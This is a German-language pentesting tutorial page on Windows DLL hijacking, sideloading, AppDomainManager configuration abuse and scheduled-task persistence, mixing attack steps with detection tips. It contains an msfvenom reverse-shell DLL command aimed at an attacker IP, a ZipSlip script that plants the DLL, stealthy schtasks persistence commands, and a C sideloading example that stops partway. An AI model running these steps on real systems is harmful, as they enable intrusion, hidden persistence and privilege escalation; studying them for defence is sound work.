# DLL-Hijacking

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Beim DLL-Hijacking wird eine vertrauenswürdige Anwendung dazu gebracht, eine schädliche DLL zu laden. Der Begriff umfasst verschiedene Taktiken wie **DLL-Spoofing, -Injection und -Side-Loading**. Es wird hauptsächlich zur Codeausführung und zum Erreichen von Persistenz und seltener zur Rechteausweitung eingesetzt. Obwohl hier die Rechteausweitung im Mittelpunkt steht, bleibt die Hijacking-Methode unabhängig vom jeweiligen Ziel dieselbe.

### <span class="translation-source-anchor" id="common-techniques"></span>Gängige Techniken

Beim DLL-Hijacking kommen verschiedene Methoden zum Einsatz, deren Wirksamkeit von der DLL-Ladestrategie der Anwendung abhängt:<sup>[[4]](#references)</sup>

1. **DLL-Ersetzung**: Eine echte DLL wird durch eine schädliche ersetzt. Optional kann DLL-Proxying verwendet werden, um die Funktionalität der ursprünglichen DLL zu erhalten.
2. **Hijacking der DLL-Suchreihenfolge**: Die schädliche DLL wird in einem Suchpfad vor der legitimen DLL platziert, um das Suchmuster der Anwendung auszunutzen.
3. **Phantom-DLL-Hijacking**: Eine schädliche DLL wird erstellt, die eine Anwendung lädt, weil sie sie für eine erforderliche, aber nicht vorhandene DLL hält.
4. **DLL-Umleitung**: Suchparameter wie `%PATH%` oder Dateien vom Typ `.exe.manifest` / `.exe.local` werden geändert, um die Anwendung zur schädlichen DLL umzuleiten.
5. **WinSxS-DLL-Ersetzung**: Die legitime DLL wird im WinSxS-Verzeichnis durch eine schädliche Variante ersetzt. Diese Methode wird häufig mit DLL-Side-Loading in Verbindung gebracht.
6. **DLL-Hijacking über relative Pfade**: Die schädliche DLL wird zusammen mit der kopierten Anwendung in einem vom Benutzer kontrollierten Verzeichnis platziert. Dies ähnelt Techniken zur binären Proxy-Ausführung.

Eine Anwendung kann auch einen **eigenen DLL-Loader** implementieren. Ein privilegierter Prozess kann ein Unterverzeichnis wie `Libraries` oder `Plugins` durchsuchen und eine ausgewählte DLL an ein Hilfsprogramm übergeben – unabhängig von der normalen Windows-DLL-Suchreihenfolge. Wenn ein anderes Konto Dateien in genau diesem Verzeichnis erstellen kann, sollte dies als Ansatzpunkt für eine Überprüfung behandelt werden: Bestätigen Sie die Prozessidentität, die effektive ACL des Verzeichnisses, die Regel zur Dateiauswahl und einen erreichbaren Ladevorgang. Ein beschreibbares Verzeichnis neben einer ausführbaren Datei belegt nicht, dass der Prozess DLLs daraus lädt.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>PE-Import-Grafting nach der Installation

Beim klassischen Side-Loading bleibt die vertrauenswürdige PE-Datei unverändert; stattdessen wird die DLL-Namensauflösung ausgenutzt. Beim **Import-Grafting** wird dagegen eine PE-Datei verändert, die bereits vom vertrauenswürdigen Programm geladen wurde. Der Angreifer fügt einen Importdeskriptor sowie die zugehörigen Lookup-/IAT-Einträge für eine vom Angreifer kontrollierte DLL hinzu. Wenn Windows diese Abhängigkeit rekursiv auflöst, bildet es die hinzugefügte DLL in den Speicher ab und führt deren Initialisierungscode innerhalb des ansonsten legitimen Prozesses aus. Dabei handelt es sich um eine Änderung der PE-Datei auf dem Datenträger, nicht um denselben Vorgang wie das Ersetzen eines IAT-Funktionszeigers in einem laufenden Prozess durch einen Laufzeit-Hook.<sup>[[31]](#references)[[32]](#references)</sup>

Die veränderte PE-Datei kann eine zwischengeschaltete Hersteller-DLL sein und muss nicht die vom Benutzer oder der Aufgabenplanung gestartete ausführbare Datei sein. Eine wiederverwendbare Kette sieht so aus:<sup>[[32]](#references)</sup>

1. Kopieren Sie die legitime ausführbare Datei und ihre Abhängigkeiten in ein vom Angreifer kontrolliertes Verzeichnis.
2. Ändern Sie die Importstrukturen einer Abhängigkeit so, dass sie auf die schädliche DLL verweisen, und behalten Sie dabei die erwarteten Exporte und das normale Verhalten der Abhängigkeit bei.
3. Richten Sie einen Autostart oder eine geplante Aufgabe ein, um die legitime ausführbare Datei zu starten. Der Loader lädt die veränderte Abhängigkeit und anschließend die neu importierte DLL. Informationen zur Auflistung von Aufgaben finden Sie unter [Privilege Escalation with Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks).
4. Vermeiden Sie aufwendige Arbeiten in `DllMain`; der beobachtete Loader erstellte einen Worker-Thread und setzte dort die gestaffelte Entschlüsselung fort.

Dies unterscheidet sich von einer Kompromittierung der Lieferkette auf Herstellerseite, wenn das Herstellerpaket sauber ist und die Importänderung nach der Installation erfolgt. Untersuchen Sie jedes Modul im bereitgestellten Verzeichnis, nicht nur die Host-EXE: Vergleichen Sie Importlisten und Hashes der Abhängigkeiten mit einer bekanntermaßen sauberen Installation, überprüfen Sie Signaturen und untersuchen Sie Hersteller-Binärdateien, die von unerwarteten beschreibbaren Speicherorten wie `C:\ProgramData` gestartet werden. Eine geplante Aufgabe, die auf einen kopierten Absturzmelder oder Updater in einem solchen Verzeichnis verweist, ist ein besonders nützlicher Ansatzpunkt.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager-Hijacking (`<exe>.config` + Angreifer-Assembly)

Klassisches DLL-Sideloading ist nicht die einzige Möglichkeit, einen vertrauenswürdigen **.NET Framework** -Prozess dazu zu bringen, Angreifercode zu laden. Wenn es sich bei der Zieldatei um eine **verwaltete** Anwendung handelt, berücksichtigt die CLR außerdem eine **Anwendungskonfigurationsdatei** mit dem Namen der ausführbaren Datei (zum Beispiel `Setup.exe.config`). Diese Datei kann einen benutzerdefinierten **AppDomainManager** festlegen. Verweist die Konfiguration auf eine vom Angreifer kontrollierte Assembly neben der EXE, lädt die CLR sie **vor dem normalen Codepfad der Anwendung** und führt sie im vertrauenswürdigen Prozess aus.<sup>[[24]](#references)</sup>

Laut dem .NET-Framework-Konfigurationsschema von Microsoft müssen sowohl `<appDomainManagerAssembly>` als auch `<appDomainManagerType>` vorhanden sein, damit der benutzerdefinierte Manager verwendet wird.<sup>[[16]](#references)[[17]](#references)</sup>

Minimale Konfiguration:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimaler Manager:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Praktische Hinweise:
- Diese Technik ist **spezifisch für .NET Framework** . Sie beruht auf der Auswertung der CLR-Konfiguration, nicht auf der Win32-DLL-Suchreihenfolge.
- Beim Host muss es sich tatsächlich um eine **verwaltete EXE** handeln. Schnelle Erstprüfung: `sigcheck -m target.exe`, `corflags target.exe` oder in den PE-Metadaten nach dem **CLR Runtime Header** suchen.
- Der Konfigurationsdateiname muss exakt dem Namen der ausführbaren Datei entsprechen (`<binary>.config`) und befindet sich üblicherweise **neben der EXE**.
- Dies ist bei **signierten Microsoft-/Hersteller-Binärdateien** nützlich, da die vertrauenswürdige EXE unverändert bleibt, während die schädliche verwaltete Assembly im selben Prozess ausgeführt wird.
- Wenn Sie bereits über ein beschreibbares Installations-/Updateverzeichnis verfügen, kann AppDomainManager-Hijacking als **erste Stufe** dienen, auf die für spätere Stufen klassisches DLL-Sideloading oder reflektives Laden folgt.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Signierter AppDomainManager-Typ als Gadget in einer Konfigurationsdatei

Beim üblichen AppDomainManager-Konfigurations-Hijacking von oben wird auf eine Angreifer-Assembly verwiesen. Ein anderer .NET-Framework-Weg verwendet eine **signierte Assembly**, die neben dem Host abgelegt oder anderweitig auflösbar ist und deren Manager-Typ vom Angreifer kontrollierte Begleitdaten ausliest. Der Angreifer muss weiterhin die Kontrolle über die benachbarte `.exe.config` des verwalteten Hosts und die sekundären Dateien haben; eine Signatur der ausgewählten Assembly macht ihre Konfigurationseingaben nicht sicher. Der Konfigurationsmechanismus entspricht dem etablierten Verhalten von AppDomainManager; die nachfolgende Verkettung mit einem signierten Typ wurde hingegen in der NetamLoader-Analyse beobachtet.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

In dieser Kette wählt die Konfiguration `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` aus `Microsoft.HostIntegration.Connectors` aus. Bei der Initialisierung wird im Anwendungsverzeichnis nach `fabric.config` gesucht. Ein Eintrag vom Typ `customType` nennt `System.Resources.ResXResourceSet` und übergibt `Resources.resx` als Konstruktorargument, wodurch ein Ressourcenparser erreicht wird, ohne eine vom Angreifer erstellte Manager-DLL mitzuliefern. Dazu müssen die zu AppFabric gehörende signierte Assembly und die angegebenen Frameworkklassen auf dem Zielsystem aufgelöst werden können; dies gilt nicht allgemein für jede verwaltete EXE.<sup>[[35]](#references)</sup> Ein konfigurierter AppDomainManager erfordert außerdem eine Anwendung mit voller Vertrauenswürdigkeit; andernfalls löst die CLR eine `TypeLoadException` aus.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Der Inhalt von `Resources.resx` ist das Deserialisierungsziel und nicht bloß eine Datendatei; siehe [RESX zu BinaryFormatter und XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). In der dokumentierten Phase leitete der XAML-Loader seinen AES-Schlüssel außerdem aus dem SHA-256-Hash der **vollständigen, in Kleinbuchstaben umgewandelten Host-Befehlszeile** ab und verwendete die ersten 16 Bytes des dekodierten Blobs als IV. Wird die Verarbeitung der Dateien mit einer anderen Befehlszeile wiederholt, schlägt die Entschlüsselung daher fehl, bevor das nächste XAML geladen wird.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager als Downloader und Bootstrap für geplante Aufgaben

Ein praktisches Angriffsmuster besteht darin, die vertrauenswürdige verwaltete EXE sowohl mit einer schädlichen `*.config`-Datei als auch mit einer schädlichen AppDomainManager-DLL zu kombinieren, die nur als **kleiner Bootstrapper** dient:<sup>[[25]](#references)</sup>

1. Der Benutzer startet einen signierten .NET-Installer oder -Updater von einem glaubwürdigen Speicherort, etwa `%USERPROFILE%\Downloads`.
2. Die danebenliegende Konfigurationsdatei veranlasst die CLR, die Angreifer-Assembly zu laden, **bevor** die eigentliche Anwendungslogik startet.
3. Der schädliche Manager führt eine **Pfadprüfung** durch (zum Beispiel nur fortfahren, wenn die Host-EXE aus `Downloads` ausgeführt wird, und die zweite Phase nur aus `%LOCALAPPDATA%` starten lassen).
4. Wenn die Prüfung erfolgreich ist, lädt er die eigentliche Payload in einen benutzerbeschreibbaren Pfad wie `%LOCALAPPDATA%\PerfWatson2.exe` herunter und richtet mit einer geplanten Aufgabe Persistenz ein.

Warum diese Variante relevant ist:
- Die signierte Host-EXE bleibt unverändert, sodass eine Triage, bei der nur die Hauptbinärdatei gehasht wird, die Kompromittierung möglicherweise übersieht.
- Einfache **pfadbasierte Analysevermeidung** ist weit verbreitet: Wird das ZIP/EXE/DLL-Trio auf den Desktop, nach Temp oder in einen Sandbox-Pfad verschoben, kann dies die Angriffskette absichtlich unterbrechen.
- Die AppDomainManager-DLL der ersten Phase kann klein und unauffällig bleiben, während das eigentliche Implantat später abgerufen wird.

Ein bei diesem Muster häufig beobachtetes Beispiel für minimale Persistenz:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` bedeutet für den betreffenden Benutzer bzw. die Sitzung **höchste verfügbare Berechtigungsstufe** ; allein dadurch wird keine SYSTEM-Berechtigungserhöhung garantiert.
- Diese Technik lässt sich oft besser als **Ausführung/Persistenz durch Missbrauch der .NET-Konfiguration** einordnen denn als klassische Manipulation der DLL-Suchreihenfolge durch eine fehlende DLL, auch wenn Angreifer beides häufig miteinander verketten.

Ansatzpunkte für die Erkennung:
- Signierte .NET-Programme, die aus **ZIP-Entpackpfaden**, `Downloads`, `%TEMP%` oder anderen benutzerbeschreibbaren Ordnern gestartet werden und bei denen sich eine **im selben Verzeichnis befindliche** `<exe>.config` befindet.
- Neue geplante Aufgaben, deren Aktion auf `%LOCALAPPDATA%`, `%APPDATA%` oder `Downloads` verweist und deren Namen Browser-/Anbieter-Updater imitieren.
- Kurzlebige verwaltete Bootstrap-Prozesse, die sofort eine weitere EXE herunterladen und anschließend `schtasks.exe` starten.
- Samples, die vorzeitig beendet werden, sofern der Pfad der ausführbaren Datei nicht mit dem erwarteten Benutzerprofilverzeichnis übereinstimmt.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Übernahme einer vorhandenen geplanten Aufgabe, um die Sideloading-Kette erneut zu starten

Suchen Sie bei der Persistenz nicht nur nach dem **Erstellen einer neuen Aufgabe**. Manche Angreifergruppen warten, bis ein legitimer Installer eine **gewöhnliche Updater-Aufgabe** erstellt, und **schreiben dann die Aufgabenaktion um** , sodass der vorhandene Name, der Autor und der Auslöser für Verteidiger vertraut wirken.

Wiederverwendbarer Ablauf:
1. Installieren bzw. starten Sie die legitime Software und ermitteln Sie die Aufgabe, die sie normalerweise erstellt.
2. Exportieren Sie die Aufgaben-XML und notieren Sie die aktuellen Werte für `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Ersetzen Sie nur die Aktion, sodass die Aufgabe Ihre **vertrauenswürdige Host-EXE** aus einem benutzerschreibbaren Staging-Verzeichnis startet, die dann die eigentliche Payload per Sideloading oder AppDomain lädt.
4. Registrieren Sie denselben Aufgabennamen erneut, anstatt ein neues, offensichtliches Persistenzartefakt zu erstellen.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Warum das unauffälliger ist:
- Der Aufgabenname kann weiterhin legitim aussehen (zum Beispiel wie der eines Anbieter-Updaters).
- Der **Taskplanerdienst** startet die Aufgabe, sodass bei der Prüfung von übergeordneten Prozessen und Vorfahren oft die erwartete Aufrufkette des Aufgabenplaners zu sehen ist und nicht `explorer.exe`.
- DFIR-Teams, die nur nach **neuen Aufgabennamen** suchen, übersehen möglicherweise eine Aufgabe, deren Registrierung bereits vorhanden war, deren Aktion nun aber auf `%LOCALAPPDATA%`, `%APPDATA%` oder einen anderen vom Angreifer kontrollierten Pfad verweist.

Schnelle Ansätze für die Suche:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Vergleichen Sie die XML-Dateien unter `C:\Windows\System32\Tasks\*` und die Metadaten `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` mit einer Baseline.
- Lösen Sie einen Alarm aus, wenn eine **wie ein Anbieter-Updater wirkende Aufgabe** aus **benutzerschreibbaren Verzeichnissen** ausgeführt wird oder eine .NET-EXE mit einer danebenliegenden `*.config`-Datei startet.

> [!TIP]
> Eine schrittweise Kette, die HTML-Staging, AES-CTR-Konfigurationen und .NET-Implants mit DLL-Sideloading kombiniert, finden Sie im folgenden Ablauf.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Eine per Sideloading geladene Stufe an die Befehlszeile des Dienstes binden

Eine per Sideloading geladene DLL kann mehr als nur den erwarteten Namen der Host-EXE und der DLL voraussetzen. Mandiant beschrieb einen Loader, der die Entschlüsselung der Payload an ein Befehlszeilenargument und den Namen der Hostdatei bindet.<sup>[[33]](#references)</sup> In einer späteren, dienstgestützten Angriffskette lud ein kopierter legitimer Host eine benachbarte `mscoree.dll`, die `LockClrVersion` exportierte und ihre eingebettete Stufe erst entschlüsselte, nachdem sie aus dem Dienstargument und dem Basisnamen der ausführbaren Hostdatei einen AES-128-Schlüssel abgeleitet hatte. Jede Eingabe wurde auf 16 Byte gekürzt oder mit NUL-Bytes aufgefüllt; der schrittweise berechnete Schlüssel lautete `argument XOR embedded_key XOR executable_basename`. Anschließend wurde die Payload ohne Padding mit AES-CBC entschlüsselt. Wird der Host umbenannt oder ohne das erwartete Argument gestartet, ändert sich der Schlüssel und die Entschlüsselung dieser Stufe schlägt fehl – selbst wenn die DLL weiterhin geladen wird. Bewahren Sie das genaue Befehlszeilenargument und den Basisnamen auf, wenn Sie diese Variante reproduzieren oder analysieren.<sup>[[34]](#references)</sup>

Dies ist ein **Nutzdaten-Gate, das auf gewöhnliches DLL-Sideloading aufsetzt**, keine neue DLL-Suchreihenfolgeregel und für sich genommen auch kein Privilegienausweitungsmechanismus. Der Sicherheitskontext des Dienstes bestimmt die resultierende Berechtigungsstufe. Der [GitHub-Workflow für C2 über Issues/Dateien](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) dokumentiert den späteren Transport separat.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Fehlende DLLs finden

Die gängigste Methode, fehlende DLLs auf einem System zu finden, besteht darin, [Procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) von Sysinternals auszuführen und **die** **folgenden zwei Filter** einzustellen:

![Gängige Techniken – Fehlende DLLs finden: Die gängigste Methode, fehlende DLLs auf einem System zu finden, besteht darin, Procmon von Sysinternals auszuführen und die folgenden zwei Filter einzustellen](<../../../images/image (961).png>)

![Gängige Techniken – Fehlende DLLs finden: Die gängigste Methode, fehlende DLLs auf einem System zu finden, besteht darin, Procmon von Sysinternals auszuführen und die folgenden zwei Filter einzustellen](<../../../images/image (230).png>)

und nur die **Dateisystemaktivität** anzeigen:

![Gängige Techniken – Fehlende DLLs finden: und nur die Dateisystemaktivität anzeigen](<../../../images/image (153).png>)

Wenn Sie **allgemein nach fehlenden DLLs** suchen, **lassen** Sie die Aufzeichnung einige **Sekunden** laufen.\
Wenn Sie in einer bestimmten ausführbaren Datei nach einer **fehlenden DLL** suchen, fügen Sie einen weiteren Filter hinzu, zum Beispiel **„Process Name“ „contains“ `<exec name>`**, führen Sie sie aus und beenden Sie die Ereigniserfassung.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Fehlende DLLs ausnutzen

Um Berechtigungen auszuweiten, suchen Sie nach einer **DLL, die ein privilegierter Prozess aus einem beschreibbaren Verzeichnis zu laden versucht** . Dies kann geschehen, wenn Sie ein Verzeichnis kontrollieren, das in der Suchreihenfolge vor dem Verzeichnis mit der legitimen DLL durchsucht wird, oder wenn die angeforderte DLL nicht vorhanden ist und Sie in eines der durchsuchten Verzeichnisse schreiben können.

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL-Suchreihenfolge

**In der** [**Microsoft-Dokumentation**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **finden Sie genaue Informationen dazu, wie DLLs geladen werden.**

**Windows-Anwendungen** suchen nach DLLs anhand einer Reihe **vordefinierter Suchpfade**, die in einer bestimmten Reihenfolge abgearbeitet werden. DLL-Hijacking entsteht, wenn eine schädliche DLL strategisch in einem dieser Verzeichnisse platziert wird, sodass sie vor der echten DLL geladen wird. Eine Möglichkeit, dies zu verhindern, besteht darin, sicherzustellen, dass die Anwendung beim Verweisen auf benötigte DLLs absolute Pfade verwendet.

Unten sehen Sie die **DLL-Suchreihenfolge auf 32-Bit-** Systemen:

1. Das Verzeichnis, aus dem die Anwendung geladen wurde.
2. Das Systemverzeichnis. Verwenden Sie die Funktion [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya), um den Pfad zu diesem Verzeichnis abzurufen.(_C:\Windows\System32_)
3. Das 16-Bit-Systemverzeichnis. Es gibt keine Funktion, mit der sich der Pfad zu diesem Verzeichnis ermitteln lässt, es wird jedoch durchsucht. (_C:\Windows\System_)
4. Das Windows-Verzeichnis. Verwenden Sie die Funktion [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya), um den Pfad zu diesem Verzeichnis abzurufen.
   1. (_C:\Windows_)
5. Das aktuelle Verzeichnis.
6. Die Verzeichnisse, die in der Umgebungsvariablen PATH aufgeführt sind. Beachten Sie, dass der anwendungsspezifische Pfad, der im Registrierungsschlüssel **App Paths** angegeben ist, nicht dazugehört. Der Schlüssel **App Paths** wird bei der Ermittlung des DLL-Suchpfads nicht verwendet.

Das ist die **standardmäßige** Suchreihenfolge bei aktiviertem **SafeDllSearchMode** . Ist diese Funktion deaktiviert, rückt das aktuelle Verzeichnis auf den zweiten Platz vor. Um diese Funktion zu deaktivieren, erstellen Sie den Registrierungswert **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** und setzen Sie ihn auf 0 (standardmäßig ist die Funktion aktiviert).

Wird die Funktion [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) mit **LOAD_WITH_ALTERED_SEARCH_PATH** aufgerufen, beginnt die Suche im Verzeichnis des ausführbaren Moduls, das **LoadLibraryEx** lädt.

Schließlich kann eine DLL über ihren absoluten Pfad statt über ihren Namen geladen werden. In diesem Fall sucht Windows nur an diesem Pfad nach der DLL selbst; Abhängigkeiten, die über ihren Namen angefordert werden, folgen weiterhin der jeweils geltenden Suchreihenfolge.

Es gibt weitere Möglichkeiten, die Suchreihenfolge zu ändern, aber ich werde sie hier nicht erläutern.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Kombinieren eines beliebigen Dateischreibzugriffs mit einem Hijacking einer fehlenden DLL

**Verwandte Technik:** [durch Oplocks gesteuertes Umschalten von Mountpoints bei privilegierter Fehlerbehebung](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Verwenden Sie **ProcMon** -Filter (`Process Name` = Ziel-EXE, `Path` endet mit `.dll`, `Result` = `NAME NOT FOUND`), um DLL-Namen zu erfassen, nach denen der Prozess sucht, die er aber nicht finden kann.<sup>[[14]](#references)</sup>
2. Wird die Binärdatei **nach einem Zeitplan oder als Dienst** ausgeführt, wird eine DLL mit einem dieser Namen im **Anwendungsverzeichnis** (Eintrag Nr. 1 in der Suchreihenfolge) bei der nächsten Ausführung geladen. In einem Fall mit einem .NET-Scanner suchte der Prozess nach `hostfxr.dll` in `C:\samples\app\`, bevor er die echte Kopie aus `C:\Program Files\dotnet\fxr\...` lud.
3. Erstellen Sie eine Payload-DLL (z. B. eine Reverse Shell) mit einem beliebigen Export: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Wenn Ihr Primitive ein **beliebiger Schreibzugriff im ZipSlip-Stil** ist, erstellen Sie ein ZIP-Archiv, dessen Eintrag aus dem Extraktionsverzeichnis herausführt, sodass die DLL im Anwendungsordner landet:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Stellen Sie das Archiv im überwachten Posteingang oder in der Freigabe bereit. Wenn die geplante Aufgabe den Prozess erneut startet, lädt dieser die schädliche DLL und führt Ihren Code mit den Rechten des Dienstkontos aus.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Konfigurationsgesteuertes Platzieren in einem DLL-Sideloading-Verzeichnis

Eine remote abgerufene **Asset-Konfiguration** kann festlegen, wo ein Client heruntergeladene Dateien speichert – nicht nur ein Manifest für ausführbare Updates. In betroffenen Windows-Versionen der Sogou-Eingabemethode vor Version 16.10 rief `SGTool.exe --appid=scdreg -update` die Konfiguration für Symbole gebrandeter Wörterbücher über HTTP ab. Die Antwort verwendete AES-256-CBC mit einem in `SGTool.exe` eingebetteten Schlüssel und IV, sodass die Verschlüsselung den Server nicht authentifizierte. Ein Angreifer, der die DNS-Auflösung oder die HTTP-Antwort kontrollierte, konnte eine verschlüsselte Ersatzkonfiguration bereitstellen. Die Download-URLs, die passenden `md5`-Werte und die `icon`-Zielpfade konnten gemeinsam geändert werden; die Prüfsumme bestätigte die vom Angreifer ausgewählten Dateien, nicht deren Herkunft vom Hersteller.<sup>[[36]](#references)</sup>

Verfolgen Sie den Pfad **Konfigurationsfeld → gespeicherte Datei → Auslöser für die Ausführung**. In diesem Fall speicherten die gefälschten Symboleinträge eine signierte ausführbare Datei unter `\SogouInput\Components\SogouComMgr.exe` und eine DLL unter `\SogouInput\Components\libcef.dll`. Eine spätere Komponenteninstallation oder ein Ladevorgang startete den ausgetauschten Manager, der die benachbarte DLL lud. Alternativ konnte der legitime Manager beim Verarbeiten von `-invoke BizCenterComBundle BizCenterCom` die bereitgestellte Hilfsdatei aus einem versionierten `\Components\biz_center\<version_number>\`-Verzeichnis starten; die Hilfsdatei lud dann die benachbarte DLL seitlich. Diese Wege können nicht gleichzeitig genutzt werden: Der erste ersetzt den Manager, den der zweite benötigt. Beide können die Anwendung beeinträchtigen, und eine neue Komponentenversion kann das bereitgestellte versionierte Verzeichnis umgehen. Die Ausführung erfolgt im Kontext der Komponente, nicht zwangsläufig mit erhöhten Rechten. Informationen zur verwandten Grenze bei nicht authentifizierten Metadaten/Prüfsummen finden Sie unter [Hijacking des Auto-Updaters](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Erzwungenes Sideloading über RTL_USER_PROCESS_PARAMETERS.DllPath

Eine fortgeschrittene Möglichkeit, den DLL-Suchpfad eines neu erstellten Prozesses gezielt zu beeinflussen, besteht darin, beim Erstellen des Prozesses mit den nativen ntdll-APIs das Feld DllPath in RTL_USER_PROCESS_PARAMETERS festzulegen. Wenn hier ein vom Angreifer kontrolliertes Verzeichnis angegeben wird, kann ein Zielprozess, der eine importierte DLL anhand ihres Namens auflöst (ohne absoluten Pfad und ohne die sicheren Ladeflags), gezwungen werden, eine schädliche DLL aus diesem Verzeichnis zu laden.

Kernidee
- Erstellen Sie die Prozessparameter mit RtlCreateProcessParametersEx und geben Sie ein benutzerdefiniertes DllPath an, das auf Ihren kontrollierten Ordner verweist (z. B. das Verzeichnis, in dem sich Ihr Dropper/Entpacker befindet).
- Erstellen Sie den Prozess mit RtlCreateUserProcess. Wenn die Zieldatei eine DLL anhand ihres Namens auflöst, berücksichtigt der Loader während der Auflösung das angegebene DllPath. Dadurch wird zuverlässiges Sideloading ermöglicht, selbst wenn sich die schädliche DLL nicht im selben Verzeichnis wie die Ziel-EXE befindet.

Notes/limitations
- Dies betrifft den gerade erstellten untergeordneten Prozess; es unterscheidet sich von SetDllDirectory, das sich nur auf den aktuellen Prozess auswirkt.
- Das Ziel muss eine DLL anhand ihres Namens importieren oder mit LoadLibrary laden (kein absoluter Pfad und keine Verwendung von LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLLs und fest codierte absolute Pfade lassen sich nicht hijacken. Weitergeleitete Exporte und SxS können die Priorität ändern.

Minimales C-Beispiel (ntdll, breite Zeichenfolgen, vereinfachte Fehlerbehandlung):

<details>
<summary>Vollständiges C-Beispiel: Erzwingen von DLL-Sideloading über RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

